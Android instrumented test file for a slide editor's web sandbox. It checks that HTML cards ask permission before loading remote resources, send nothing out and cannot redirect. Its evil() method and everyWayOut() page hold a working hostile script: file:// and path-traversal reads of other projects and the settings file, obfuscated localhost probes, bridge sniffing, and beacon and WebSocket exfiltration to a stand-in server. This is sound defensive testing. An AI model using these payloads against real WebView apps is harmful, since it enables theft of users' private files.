package com.fadcam.ui.faditor.motion.emu;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.Canvas;
import android.graphics.Color;
import android.view.View;

import androidx.test.ext.junit.runners.AndroidJUnit4;

import com.fadcam.ui.faditor.ai.bridge.ComputerAi;
import com.fadcam.ui.faditor.ai.bridge.TalkClient;
import com.fadcam.ui.faditor.model.FaditorProject;
import com.fadcam.ui.faditor.model.GeneratedSource;
import com.fadcam.ui.faditor.model.TextOverlayItem;
import com.fadcam.ui.faditor.slides.GeneratedSlideView;
import com.fadcam.ui.faditor.slides.SlideCaptureEngine;
import com.fadcam.ui.faditor.slides.SlideRenderer;
import com.fadcam.ui.faditor.slides.SlideWeb;

import org.junit.After;
import org.junit.Before;
import org.junit.Test;
import org.junit.runner.RunWith;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.InetAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

/**
 * What leaves the phone, on a real Android. A card from someone else asks nothing of any server until the person says
 * so; then it gets pictures and the like, and still sends nothing. A stranger's server stands in on this phone (the
 * one address plain http may use), and counts who knocks. And Joybot's
 * chat, told to talk to a computer over Wi-Fi, must know that this phone refused, not blame the computer.
 */
@RunWith(AndroidJUnit4.class)
public class OutsideWorldTest {
    private static final int W = 540, H = 960;

    private ServerSocket server;
    private final List<String> asked = Collections.synchronizedList(new ArrayList<>());
    /** What the website has besides its picture: path, then kind, bytes and (maybe) how slow. */
    private final java.util.Map<String, Object[]> site = new java.util.concurrent.ConcurrentHashMap<>();
    private Context app;
    private File dir;

    @Before public void startStrangersServer() throws Exception {
        app = MotionEmu.ins().getTargetContext();
        dir = MotionEmu.dir("outside-world");
        app.getSharedPreferences("slide_web", Context.MODE_PRIVATE).edit().clear().commit();
        server = new ServerSocket(0, 50, InetAddress.getByName("127.0.0.1"));
        SlideWeb.standInPort = server.getLocalPort();
        final byte[] pink = png(Color.MAGENTA);
        Thread t = new Thread(() -> {
            while (!server.isClosed()) {
                try (Socket s = server.accept()) {
                    s.setSoTimeout(2000);
                    BufferedReader in = new BufferedReader(new InputStreamReader(s.getInputStream()));
                    String first = in.readLine();
                    if (first == null) { asked.add("a bare connection"); continue; }
                    asked.add(first.replace(" HTTP/1.1", ""));
                    OutputStream o = s.getOutputStream();
                    String[] path = first.split(" ");
                    Object[] page = path.length > 1 ? site.get(path[1]) : null;
                    if (page != null && page.length > 2) Thread.sleep((Integer) page[2]);   // a slow website
                    if (page != null && "to".equals(page[0])) {   // passes it on to another address
                        o.write(bytes("HTTP/1.1 302 Found\r\nLocation: " + page[1] + "\r\nConnection: close\r\nContent-Length: 0\r\n\r\n"));
                        o.flush();
                        continue;
                    }
                    byte[] body = page == null ? pink : (byte[]) page[1];
                    o.write(("HTTP/1.1 200 OK\r\nContent-Type: " + (page == null ? "image/png" : page[0]) + "\r\nConnection: close\r\n"
                            + "Access-Control-Allow-Origin: *\r\nContent-Length: " + body.length + "\r\n\r\n")
                            .getBytes(StandardCharsets.US_ASCII));
                    o.write(body);
                    o.flush();
                } catch (Exception ignored) { }
            }
        }, "strangers-server");
        t.setDaemon(true);
        t.start();
    }

    @After public void stopServer() throws Exception {
        SlideWeb.setAsker(null);
        SlideWeb.standInPort = -1;
        server.close();
    }

    // ── everything a card may bring from the web, not only pictures ──────

    /** A picture, a style sheet, a font, a script library and data that leads to more data: a coloured box for each that worked. */
    private File wholeSite(String name) throws Exception {
        site.put("/look.css", new Object[]{"text/css", bytes("#css{background:#00f}")});
        site.put("/lib.js", new Object[]{"text/javascript", bytes("window.lib=function(i,c){document.getElementById(i).style.background=c};lib('js','#ff0');")});
        site.put("/data.json", new Object[]{"application/json", bytes("{\"next\":\"" + url("more.json") + "\"}"), 2500});
        site.put("/more.json", new Object[]{"application/json", bytes("{\"colour\":\"#0ff\"}"), 1500});
        ByteArrayOutputStream font = new ByteArrayOutputStream();
        try (java.io.InputStream in = app.getAssets().open("doto.ttf")) {
            byte[] buf = new byte[8192];
            for (int n; (n = in.read(buf)) != -1; ) font.write(buf, 0, n);
        }
        site.put("/far.ttf", new Object[]{"font/ttf", font.toByteArray()});
        StringBuilder boxes = new StringBuilder("<img src=\"" + url("picture.png") + "\" id=\"pic\" style=\"position:absolute;left:0;top:0;width:100px;height:100px\">");
        String[] ids = {"css", "js", "data", "font"};
        for (int i = 0; i < ids.length; i++) {
            boxes.append("<div id=\"").append(ids[i]).append("\" style=\"position:absolute;left:0;top:").append((i + 1) * 110).append("px;width:100px;height:100px\"></div>");
        }
        return write(name, page(boxes + "<div id=\"label\" style=\"position:absolute;top:800px\">HELLO</div>",
                "<link rel=\"stylesheet\" href=\"" + url("look.css") + "\"><style>@font-face{font-family:Far;src:url(" + url("far.ttf") + ")}</style>"
                        + "<script src=\"" + url("lib.js") + "\"></script><script>"
                        + "fetch('" + url("data.json") + "').then(function(r){return r.json()}).then(function(d){return fetch(d.next)})"
                        + ".then(function(r){return r.json()}).then(function(d){lib('data',d.colour)});"
                        + "document.fonts.load('20px Far').then(function(l){if(l.length&&l[0].status==='loaded')lib('font','#f80')});</script>"));
    }

    private static final String ALL_THERE = "picture ff00ff, css 0000ff, js ffff00, data 00ffff, font ff8800";

    private static String boxes(Bitmap b) {
        String[] names = {"picture", "css", "js", "data", "font"};
        StringBuilder out = new StringBuilder();
        for (int i = 0; i < names.length; i++) {
            out.append(i == 0 ? "" : ", ").append(names[i]).append(' ').append(String.format("%06x", b.getPixel(50, i * 110 + 50) & 0xffffff));
        }
        return out.toString();
    }

    @Test public void everyKindLoadsTheSameInThePreviewAndTheFilm() throws Exception {
        File html = wholeSite("all");
        SlideWeb.allow(app, "outside-all", Collections.singleton("127.0.0.1"));
        assertEquals("the film waited for a slow website", ALL_THERE, boxes(film(html, "all")));
        GeneratedSlideView v = preview(html);
        String line = "var o=[document.getElementById('pic').naturalWidth];['css','js','data','font'].forEach(function(i){"
                + "o.push(getComputedStyle(document.getElementById(i)).backgroundColor.replace(/ /g,''))});o.join(' ')";
        String all = "64 rgb(0,0,255) rgb(255,255,0) rgb(0,255,255) rgb(255,136,0)", colours = js(v, line);
        for (int i = 0; i < 120 && !all.equals(colours); i++) {
            Thread.sleep(500);
            colours = js(v, line);
        }
        MotionEmu.ins().runOnMainSync(v::destroy);
        assertEquals("the preview", all, colours);
    }

    @Test public void copiesOfEveryKindKeepTheFilmTheSameUntilRefreshed() throws Exception {
        File html = wholeSite("copies");
        File project = html.getParentFile().getParentFile();
        SlideWeb.allow(app, project.getName(), Collections.singleton("127.0.0.1"));
        film(html, "copies");
        assertTrue("saved", SlideWeb.saveCopies(app, project));
        site.put("/look.css", new Object[]{"text/css", bytes("#css{background:#0f0}")});   // the website changes
        asked.clear();
        assertEquals("the film doesn't", ALL_THERE, boxes(film(html, "copies")));
        assertEquals("and nobody was asked", "[]", asked.toString());
        assertEquals("refreshed", "[]", SlideWeb.refreshCopies(app, project).toString());
        assertEquals("now it does", ALL_THERE.replace("css 0000ff", "css 00ff00"), boxes(film(html, "copies")));
        server.close();
        List<String> failed = SlideWeb.refreshCopies(app, project);
        assertEquals("each address that didn't answer is named", 6, failed.size());
        assertTrue(failed.toString(), failed.contains(url("look.css")));
        app.getSharedPreferences("slide_web", Context.MODE_PRIVATE).edit().clear().commit();
        for (File f : new File(app.getCacheDir(), "slide_web/" + project.getName()).listFiles()) assertTrue(f.delete());
        assertEquals("no internet, another phone: the old copies stay",
                ALL_THERE.replace("css 0000ff", "css 00ff00"), boxes(film(html, "copies")));
    }

    @Test public void somethingThatNeverArrivesDoesNotHoldTheFilmAndIsNamed() throws Exception {
        File html = write("slow", page("<div id=\"label\">HELLO</div>", "<script>fetch('" + url("never.json") + "')</script>"));
        site.put("/never.json", new Object[]{"application/json", bytes("{}"), 300_000});
        File folder = html.getParentFile().getParentFile();
        SlideWeb.allow(app, folder.getName(), Collections.singleton("127.0.0.1"));
        List<String> said = Collections.synchronizedList(new ArrayList<>());
        SlideWeb.setAsker(new SlideWeb.Asker() {
            @Override public void wants(String project, String place, boolean picture) { said.add("asked"); }
            @Override public void failed(String project, String url) { said.add(url); }
        });
        long t = System.currentTimeMillis();
        film(html, "slow");
        long took = System.currentTimeMillis() - t;
        MotionEmu.ins().waitForIdleSync();
        assertTrue("it waited, and not for ever: " + took, took > 5000 && took < 150_000);
        assertEquals("the address that didn't answer", "[" + url("never.json") + "]", said.toString());
    }

    // ── a website that passes the request on to another one ──────────────

    private File passedOn(String name, String to) throws Exception {
        site.put("/moved.png", new Object[]{"to", to});
        return write(name, page("<img src=\"" + url("moved.png") + "\" style=\"position:absolute;left:100px;top:300px;width:300px;height:300px\">", ""));
    }

    private static List<String> listen() {
        List<String> said = Collections.synchronizedList(new ArrayList<>());
        SlideWeb.setAsker(new SlideWeb.Asker() {
            @Override public void wants(String project, String place, boolean picture) { said.add("may I: " + place); }
            @Override public void failed(String project, String url) { said.add("failed: " + url); }
        });
        return said;
    }

    @Test public void anAllowedWebsiteCannotPassAStrangersCardOnWithoutAsking() throws Exception {
        File html = passedOn("passed", "http://localhost:" + server.getLocalPort() + "/second.png");
        SlideWeb.allow(app, "outside-passed", Collections.singleton("127.0.0.1"));
        List<String> said = listen();
        int pink = count(film(html, "passed"))[0];
        MotionEmu.ins().waitForIdleSync();
        assertFalse("the second website was not asked: " + asked, asked.toString().contains("/second.png"));
        assertEquals("the person was", "[may I: localhost]", said.toString());
        assertEquals("the picture is left out", 0, pink);
        SlideWeb.allow(app, "outside-passed", Collections.singleton("localhost"));
        assertTrue("allowed, it is there", count(film(html, "passed"))[0] > 1000);
    }

    @Test public void aPersonsOwnCardIsPassedOnWithoutAQuestion() throws Exception {
        File html = passedOn("passed-own", "http://localhost:" + server.getLocalPort() + "/second.png");
        SlideWeb.personWrote(app, "outside-passed-own", "<img src=\"" + url("moved.png") + "\">", null);
        List<String> said = listen();
        assertTrue("the picture is there", count(film(html, "passed-own"))[0] > 1000);
        MotionEmu.ins().waitForIdleSync();
        assertEquals("nobody asked", "[]", said.toString());
    }

    @Test public void nobodyIsPassedOnToTheAppsOwnDoor() throws Exception {
        List<String> knocks = Collections.synchronizedList(new ArrayList<>());
        try (ServerSocket door = new ServerSocket(0, 50, InetAddress.getByName("127.0.0.1"))) {
            Thread t = new Thread(() -> {
                while (!door.isClosed()) {
                    try (Socket k = door.accept()) { knocks.add("knock"); } catch (Exception ignored) { }
                }
            }, "own-door");
            t.setDaemon(true);
            t.start();
            File html = passedOn("passed-door", "http://127.0.0.1:" + door.getLocalPort() + "/command");
            SlideWeb.personWrote(app, "outside-passed-door", "<img src=\"" + url("moved.png") + "\">", null);
            film(html, "passed-door");
            assertTrue("the website was asked: " + asked, asked.toString().contains("/moved.png"));
            assertEquals("the app's door was not", "[]", knocks.toString());
        }
    }

    // ── a hostile page ───────────────────────────────────────────────────

    /** A script from the web that tries every way into the app it knows. What it gets is in {@code got}. */
    private String evil(File secrets, int door) {
        String f = "file://" + secrets.getPath() + "/";
        return "window.got=[];window.tried=0;(function(){function g(w){got.push(w)}"
                + "function img(u,w){tried++;var i=new Image();i.onload=function(){g(w)};i.src=u;document.body.appendChild(i)}"
                + "function get(u,w){tried++;try{fetch(u).then(function(r){return r.text()}).then(function(t){if(t)g(w)}).catch(function(){})}catch(e){}"
                + "try{var x=new XMLHttpRequest();x.open('GET',u);x.onload=function(){if(x.responseText)g(w+' (xhr)')};x.send()}catch(e){}}"
                + "img('" + f + "secret.png','another project: picture');"
                + "img('../../faditor/projects/zz-secret/slides/secret.png','another project: picture by ..');"
                + "img('%2e%2e/%2e%2e/faditor/projects/zz-secret/slides/secret.png','another project: picture by hidden ..');"
                + "get('" + f + "secret.js','another project: file');"
                + "get('file://" + new File(app.getDataDir(), "shared_prefs/slide_web.xml").getPath() + "','settings');"
                + "get('../../faditor/projects/zz-secret/slides/secret.js','another project: file by ..');"
                + "img('content://media/external/images/media/1','the gallery');"
                + "var s=document.createElement('script');s.src='" + f + "secret.js';s.onload=function(){if(window.stolen)g('another project: script')};document.body.appendChild(s);"
                + "var l=document.createElement('link');l.rel='stylesheet';l.href='" + f + "secret.css';l.onload=function(){"
                + "if(getComputedStyle(document.body).outlineStyle==='dotted')g('another project: style')};document.head.appendChild(l);"
                + "['127.0.0.1','localhost','127.1','2130706433','[::1]','0.0.0.0'].forEach(function(h){get('http://'+h+':" + door + "/command','door '+h);"
                + "img('http://'+h+':" + door + "/command.png','door picture '+h)});"
                + "try{var d=document.createElement('iframe');document.body.appendChild(d);var w=d.contentWindow||window[0];"
                + "if(w&&w.localStorage)g('the store all cards share')}catch(e){}"
                + "try{if(window[0]&&window[0].indexedDB){var o=window[0].indexedDB.open('x');o.onsuccess=function(){g('the database all cards share')}}}catch(e){}"
                + "try{if(window.indexedDB)g('a database')}catch(e){}"
                + "var d2=document.createElement('iframe');d2.src='" + f + "secret.html';document.body.appendChild(d2);"
                + "document.body.insertAdjacentHTML('beforeend','<iframe srcdoc=\"<script>parent.got.push(1)<\\/script>\"></iframe>');"
                + "['Android','android','AndroidBridge','searchBoxJavaBridge_','accessibility','accessibilityTraversal','Joybot','JoyCreator'].forEach(function(n){if(window[n])g('a bridge: '+n)});"
                + "if(window.confirm('Allow?'))g('a yes');if(window.prompt('Your key?','x')!==null)g('an answer');"
                + "try{if(navigator.geolocation)navigator.geolocation.getCurrentPosition(function(){g('where she is')})}catch(e){}"
                + "try{window.open('intent://x#Intent;package=" + app.getPackageName() + ";end')}catch(e){}"
                + "localStorage.setItem('mine','1');if(localStorage.getItem('left by another card'))g('another card\\'s store');"
                + "localStorage.setItem('left by another card','1');"
                + "setTimeout(function(){location.href='" + f + "secret.html'},3000);})();";
    }

    @Test public void aHostilePageGetsNothingOfTheApps() throws Exception {
        File secrets = new File(app.getFilesDir(), "faditor/projects/zz-secret/slides");
        assertTrue(secrets.isDirectory() || secrets.mkdirs());
        try (FileOutputStream o = new FileOutputStream(new File(secrets, "secret.png"))) { o.write(png(Color.MAGENTA)); }
        put(new File(secrets, "secret.js"), "window.stolen='a key';");
        put(new File(secrets, "secret.css"), "body{outline:1px dotted red}");
        put(new File(secrets, "secret.html"), "<title>secret</title>secret");
        SlideWeb.allow(app, "outside-hostile", Collections.singleton("127.0.0.1"));
        SlideWeb.allow(app, "outside-hostile", java.util.Arrays.asList("localhost", "127.1", "2130706433", "0.0.0.0", "[::1]", "::1"));   // even then
        app.getSharedPreferences("slide_web", Context.MODE_PRIVATE).edit().putString("x", "a key").commit();
        List<String> knocks = Collections.synchronizedList(new ArrayList<>());
        try (ServerSocket door = new ServerSocket(0, 50, InetAddress.getByName("127.0.0.1"))) {
            Thread t = new Thread(() -> {
                while (!door.isClosed()) {
                    try (Socket k = door.accept()) {
                        k.setSoTimeout(1000);
                        knocks.add("" + new BufferedReader(new InputStreamReader(k.getInputStream())).readLine());
                        k.getOutputStream().write(bytes("HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nConnection: close\r\nContent-Length: 2\r\n\r\nok"));
                    } catch (Exception ignored) { }
                }
            }, "the-apps-own-door");
            t.setDaemon(true);
            t.start();
            site.put("/evil.js", new Object[]{"text/javascript", bytes(evil(secrets, door.getLocalPort()))});
            File html = write("hostile", page("<div id=\"label\">HELLO</div>", "<script src=\"" + url("evil.js") + "\"></script>"));

            // The same page with no guard, so this test is known to be able to find a way in.
            android.webkit.WebView[] bare = new android.webkit.WebView[1];
            MotionEmu.ins().runOnMainSync(() -> {
                bare[0] = new android.webkit.WebView(app);
                bare[0].getSettings().setJavaScriptEnabled(true);
                bare[0].getSettings().setDomStorageEnabled(true);
                bare[0].getSettings().setAllowFileAccess(true);
                bare[0].setWebViewClient(new android.webkit.WebViewClient() {
                    @Override public boolean shouldOverrideUrlLoading(android.webkit.WebView v, android.webkit.WebResourceRequest q) { return true; }
                });
                layOut(bare[0]);
                bare[0].loadUrl(android.net.Uri.fromFile(html).toString());
            });
            Thread.sleep(9000);
            String open = js(bare[0], "window.got?got.join(', '):'gone'");
            for (int i = 0; i < 120 && !(open.contains("another project") && !knocks.isEmpty()); i++) {
                Thread.sleep(500);
                open = js(bare[0], "window.got?got.join(', '):'gone'");
            }
            MotionEmu.ins().runOnMainSync(() -> bare[0].destroy());
            MotionEmu.log("hostile, no guard: " + open + " | knocks " + knocks);
            assertTrue("with no guard it gets in: " + open, open.contains("another project") && !knocks.isEmpty());

            knocks.clear();
            GeneratedSlideView v = preview(html);
            for (int i = 0; i < 120 && !js(v, "String(window.tried)").matches("\\d\\d+"); i++) Thread.sleep(500);
            Thread.sleep(9000);   // time for what it tried to come to something
            String got = js(v, "window.got?got.join(', '):'gone'"), tried = js(v, "String(window.tried)"), where = js(v, "location.href");
            MotionEmu.log("hostile, guarded: [" + got + "] tried " + tried + " at " + where + " | knocks " + knocks);
            MotionEmu.ins().runOnMainSync(v::destroy);
            assertEquals("what it got", "", got);
            assertTrue("it did try: " + tried, Integer.parseInt(tried) > 10);
            assertTrue("still on its own page: " + where, where.endsWith("/slides/slide.html"));
            film(html, "hostile");
            Thread.sleep(1500);
            assertEquals("knocks at the app's own door", "[]", knocks.toString());
        } finally {
            for (File f : secrets.listFiles()) f.delete();
            secrets.delete();
            secrets.getParentFile().delete();
        }
    }

    private GeneratedSlideView preview(File html) throws Exception {
        GeneratedSlideView[] v = new GeneratedSlideView[1];
        MotionEmu.ins().runOnMainSync(() -> {
            v[0] = new GeneratedSlideView(app);
            layOut(v[0]);
            v[0].loadSlide(html);
        });
        boolean[] ready = new boolean[1];
        for (int i = 0; i < 240 && !ready[0]; i++) {
            Thread.sleep(500);
            MotionEmu.ins().runOnMainSync(() -> ready[0] = v[0].isReady());
        }
        assertTrue("the preview comes up", ready[0]);
        return v[0];
    }

    /** What a line of script in the page comes to, as plain words. */
    private static String js(GeneratedSlideView v, String line) throws Exception {
        android.webkit.WebView[] page = new android.webkit.WebView[1];
        MotionEmu.ins().runOnMainSync(() -> {
            for (int i = 0; i < v.getChildCount(); i++) if (v.getChildAt(i) instanceof android.webkit.WebView) page[0] = (android.webkit.WebView) v.getChildAt(i);
        });
        return js(page[0], line);
    }

    private static String js(android.webkit.WebView v, String line) throws Exception {
        java.util.concurrent.LinkedBlockingQueue<String> out = new java.util.concurrent.LinkedBlockingQueue<>();
        MotionEmu.ins().runOnMainSync(() -> v.evaluateJavascript(line, a -> out.add(String.valueOf(a))));
        String a = out.poll(60, java.util.concurrent.TimeUnit.SECONDS);
        assertNotNull("the page answers", a);
        return a.startsWith("\"") ? new org.json.JSONArray("[" + a + "]").getString(0) : a;
    }

    private static byte[] bytes(String s) { return s.getBytes(StandardCharsets.UTF_8); }

    @Test public void oncePermittedTheFilmHasThePictureAndStillSendsNothing() throws Exception {
        File html = write("allowed", everyWayOut());
        SlideWeb.allow(app, "outside-allowed", Collections.singleton("127.0.0.1"));
        Bitmap b = film(html, "allowed");
        MotionEmu.log("allowed asked: " + asked);
        int[] n = count(b);
        assertTrue("the picture from the web is in the film (" + n[0] + ")", n[0] > 1000);
        assertTrue("her own too", n[1] > 1000);
        for (String no : new String[]{"POST", "/beacon", "/socket", "/frame", "/events"}) {
            assertFalse("nothing goes out by " + no + ": " + asked, asked.toString().contains(no));
        }
    }

    @Test public void aStrangersCardAsksOnceAndNotNowIsRemembered() throws Exception {
        List<String> questions = Collections.synchronizedList(new ArrayList<>());
        SlideWeb.setAsker((project, place, picture) -> questions.add(project + " " + place));
        File html = write("stranger", page("<img src=\"" + url("picture.png") + "\" style=\"width:540px;height:300px\">"
                + "<div id=\"label\">HELLO</div>", ""));
        film(html, "stranger");
        MotionEmu.ins().waitForIdleSync();
        assertEquals("the question", "[outside-stranger 127.0.0.1]", questions.toString());
        SlideWeb.notNow(app, "outside-stranger", Collections.singleton("127.0.0.1"));
        int[] n = count(film(html, "stranger"));
        MotionEmu.ins().waitForIdleSync();
        assertEquals("not asked again", 1, questions.size());
        assertEquals("nothing loaded", "[]", asked.toString());
        assertTrue("a note stands there (" + n[2] + ")", n[0] == 0 && n[2] > 100);
    }

    @Test public void aSavedCopyWorksWithNoInternet() throws Exception {
        File html = write("saved", page("<img src=\"" + url("picture.png") + "\" style=\"width:540px;height:300px\">"
                + "<div id=\"label\">HELLO</div>", ""));
        File project = html.getParentFile().getParentFile();
        SlideWeb.allow(app, project.getName(), Collections.singleton("127.0.0.1"));
        film(html, "saved");
        assertTrue("a copy is offered", SlideWeb.offerCopies(app, project));
        assertFalse("only once", SlideWeb.offerCopies(app, project));
        assertTrue("saved", SlideWeb.saveCopies(app, project));
        assertTrue("nothing left to save", SlideWeb.unsaved(app, project).isEmpty());
        server.close();
        // Another phone: no answers, no cache, only the project's own folder.
        app.getSharedPreferences("slide_web", Context.MODE_PRIVATE).edit().clear().commit();
        for (File f : new File(app.getCacheDir(), "slide_web/" + project.getName()).listFiles()) assertTrue(f.delete());
        assertTrue("the picture is in the film", count(film(html, "saved"))[0] > 1000);
    }

    @Test public void aPictureThatDoesNotAnswerIsSaidAndDrawnOnceItDoes() throws Exception {
        server.close();
        File html = write("gone", page("<img src=\"" + url("picture.png") + "\" style=\"width:540px;height:300px\">"
                + "<div id=\"label\">HELLO</div>", ""));
        File folder = html.getParentFile().getParentFile();
        SlideWeb.allow(app, folder.getName(), Collections.singleton("127.0.0.1"));
        FaditorProject p = new FaditorProject("Missing picture");
        TextOverlayItem card = new TextOverlayItem("card", Color.WHITE, .5f, .5f, .1f, 0f);
        card.setGeneratedSource(new GeneratedSource(GeneratedSource.MODE_OVERLAY, android.net.Uri.fromFile(html).toString(),
                "missingcard", 1000, W, H));
        p.getTimeline().addTextOverlay(card);
        assertNull(SlideRenderer.renderOverlayOne(app, folder, card));
        Bitmap b = BitmapFactory.decodeFile(new File(android.net.Uri.parse(card.getGeneratedSource().renderSequenceDir).getPath(),
                "frame0000.png").getPath());
        MotionEmu.save(b, new File(dir, "missing.png"));
        assertTrue("a note, not a hole", count(b)[2] > 100);
        assertEquals("said before the film", "[" + url("picture.png") + "]", SlideWeb.missingFrom(folder, p).toString());
        assertTrue("nothing waits to be drawn", SlideRenderer.collectUnrenderedOverlays(folder, p).isEmpty());
        assertTrue("tried again for the next film", SlideWeb.drawMissingAgain(app, folder, p));
        assertEquals(1, SlideRenderer.collectUnrenderedOverlays(folder, p).size());
        put(html, page("<div id=\"label\">HELLO</div>", ""));   // the picture isn't missing any more
        assertNull(SlideRenderer.renderOverlayOne(app, folder, card));
        assertTrue("and then nothing is", SlideWeb.missingFrom(folder, p).isEmpty());
    }

    private Bitmap film(File html, String name) throws Exception {
        File frames = new File(dir, name + "-frames");
        SlideCaptureEngine.Result r = new SlideCaptureEngine()
                .capturePngSequence(app, html.getAbsolutePath(), W, H, 5, 1000, frames);
        assertTrue("the card still draws: " + r.error, r.ok);
        Bitmap b = BitmapFactory.decodeFile(new File(frames, "frame0004.png").getPath());
        assertNotNull("a last frame", b);
        MotionEmu.save(b, new File(dir, name + "-last.png"));
        return b;
    }

    @Test public void aSlideInAFilmAsksNoServerForAnything() throws Exception {
        File html = write("film", everyWayOut());
        File frames = new File(dir, "film-frames");
        SlideCaptureEngine.Result r = new SlideCaptureEngine()
                .capturePngSequence(app, html.getAbsolutePath(), W, H, 5, 1000, frames);
        assertTrue("the slide still draws: " + r.error, r.ok);
        Thread.sleep(3000);
        MotionEmu.log("film asked: " + asked);
        Bitmap b = BitmapFactory.decodeFile(new File(frames, "frame0004.png").getPath());
        assertNotNull("a last frame", b);
        MotionEmu.save(b, new File(dir, "film-last.png"));
        assertEquals("servers asked while drawing the film", "[]", asked.toString());
        looksRight(b);
    }

    @Test public void theSlidePreviewAsksNoServerForAnything() throws Exception {
        File html = write("preview", everyWayOut());
        GeneratedSlideView[] v = new GeneratedSlideView[1];
        MotionEmu.ins().runOnMainSync(() -> {
            v[0] = new GeneratedSlideView(app);
            v[0].setLayerType(View.LAYER_TYPE_SOFTWARE, null);
            layOut(v[0]);
            v[0].loadSlide(html);
        });
        boolean[] ready = new boolean[1];
        for (int i = 0; i < 240 && !ready[0]; i++) {
            Thread.sleep(500);
            MotionEmu.ins().runOnMainSync(() -> ready[0] = v[0].isReady());
        }
        Thread.sleep(3000);
        MotionEmu.log("preview asked: " + asked);
        MotionEmu.ins().runOnMainSync(() -> v[0].destroy());
        assertTrue("the preview comes up", ready[0]);
        assertEquals("servers asked while showing the preview", "[]", asked.toString());
    }

    @Test public void aSlideCannotGoSomewhereElse() throws Exception {
        for (String away : new String[]{
                "<script>location.href='" + url("jump?what=she-typed") + "';</script>",
                "<meta http-equiv=\"refresh\" content=\"0;url=" + url("refresh") + "\">",
                "<form id=\"f\" action=\"" + url("form") + "\"></form><script>document.getElementById('f').submit();</script>"}) {
            File html = write("away", page("<div id=\"label\">AWAY</div>", away));
            GeneratedSlideView[] v = new GeneratedSlideView[1];
            MotionEmu.ins().runOnMainSync(() -> {
                v[0] = new GeneratedSlideView(app);
                layOut(v[0]);
                v[0].loadSlide(html);
            });
            Thread.sleep(4000);
            MotionEmu.ins().runOnMainSync(() -> v[0].destroy());
        }
        assertEquals("servers a slide went to", "[]", asked.toString());
    }

    @Test public void overWifiThisPhoneSaysItRefused() {
        for (ComputerAi.Kind k : new ComputerAi.Kind[]{ComputerAi.Kind.OPENCODE, ComputerAi.Kind.HERMES}) {
            String base = ComputerAi.address("192.168.1.20", k);
            TalkClient.Reply r = TalkClient.of(k, base, "pretend", new TalkClient.UrlHttp()).check();
            assertEquals(k + " over Wi-Fi", "WIFI_NOT_YET", r.problem.name());
            r = TalkClient.of(k, base, "pretend", new TalkClient.UrlHttp()).send("hello");
            assertEquals(k + " over Wi-Fi, a message", "WIFI_NOT_YET", r.problem.name());
        }
    }

    @Test public void overTheCableTheLineIsOpen() {
        // The stand-in server answers 200 to everything: that is enough for OpenCode's check.
        TalkClient.Reply r = TalkClient.of(ComputerAi.Kind.OPENCODE, "http://127.0.0.1:" + server.getLocalPort(), "",
                new TalkClient.UrlHttp()).check();
        assertEquals("over the cable", "NONE", r.problem.name());
        assertTrue("it arrived: " + asked, asked.toString().contains("/global/health"));
    }

    // ------------------------------------------------------------------

    private static void layOut(View v) {
        v.measure(View.MeasureSpec.makeMeasureSpec(W, View.MeasureSpec.EXACTLY),
                View.MeasureSpec.makeMeasureSpec(H, View.MeasureSpec.EXACTLY));
        v.layout(0, 0, W, H);
    }

    /** Points of the stranger's picture (magenta), her own (green), and the words of a note at the top. */
    private static int[] count(Bitmap b) {
        int pink = 0, green = 0, note = 0;
        for (int y = 0; y < b.getHeight(); y += 2) {
            for (int x = 0; x < b.getWidth(); x += 2) {
                int c = b.getPixel(x, y);
                if (Color.red(c) > 200 && Color.green(c) < 60 && Color.blue(c) > 200) pink++;
                if (Color.red(c) < 60 && Color.green(c) > 200 && Color.blue(c) < 60) green++;
                if (y < 300 && Color.red(c) > 180 && Color.green(c) > 180 && Color.blue(c) > 180) note++;
            }
        }
        MotionEmu.log("film: pink " + pink + " green " + green + " note " + note);
        return new int[]{pink, green, note};
    }

    /** The person's own picture beside the slide is drawn; the stranger's (magenta) is not, a note is. */
    private static void looksRight(Bitmap b) {
        int[] n = count(b);
        assertTrue("her own picture shows (" + n[1] + ")", n[1] > 1000);
        assertEquals("the stranger's picture does not", 0, n[0]);
        assertTrue("a note stands in its place (" + n[2] + ")", n[2] > 100);
    }

    private static void put(File f, String html) throws Exception {
        try (FileOutputStream o = new FileOutputStream(f)) { o.write(html.getBytes(StandardCharsets.UTF_8)); }
    }

    private String url(String path) { return "http://127.0.0.1:" + server.getLocalPort() + "/" + path; }

    private String everyWayOut() {
        return page("<img src=\"" + url("picture.png") + "\" style=\"position:absolute;left:0;top:0;width:540px;height:300px\">"
                        + "<img src=\"mine.png\" style=\"position:absolute;left:0;top:320px;width:200px;height:200px\">"
                        + "<div style=\"position:absolute;left:220px;top:320px;width:300px;height:200px;background-image:url("
                        + url("background.png") + ")\"></div>"
                        + "<iframe src=\"" + url("frame") + "\" style=\"position:absolute;top:600px\"></iframe>"
                        + "<video src=\"" + url("film.mp4") + "\" autoplay muted></video>"
                        + "<div id=\"label\" style=\"position:absolute;top:800px\">HELLO</div>",
                "<link rel=\"stylesheet\" href=\"" + url("look.css") + "\">"
                        + "<link rel=\"preconnect\" href=\"" + url("") + "\">"
                        + "<link rel=\"prefetch\" href=\"" + url("prefetch") + "\">"
                        + "<style>@font-face{font-family:Far;src:url(" + url("far.woff2") + ")}#label{font-family:Far}</style>"
                        + "<script>try{(new Image()).src='" + url("script-picture.png?what=she-typed") + "';}catch(e){}"
                        + "try{window['fet'+'ch']('" + url("fetched") + "').catch(function(){});}catch(e){}"
                        + "try{navigator.sendBeacon('" + url("beacon") + "','she typed this');}catch(e){}"
                        + "try{new WebSocket('" + url("socket").replace("http:", "ws:") + "');}catch(e){}"
                        + "try{new EventSource('" + url("events") + "');}catch(e){}</script>");
    }

    private static String page(String body, String more) {
        return "<!doctype html><html><head><meta charset=\"utf-8\"><style>html,body{margin:0;background:#000;color:#777}"
                + "#stage{width:" + W + "px;height:" + H + "px;position:relative;overflow:hidden}</style></head><body>"
                + "<div id=\"stage\">" + body + "</div>" + more
                + "<script src=\"gsap.min.js\"></script><script src=\"faditor_runtime.js\"></script><script>"
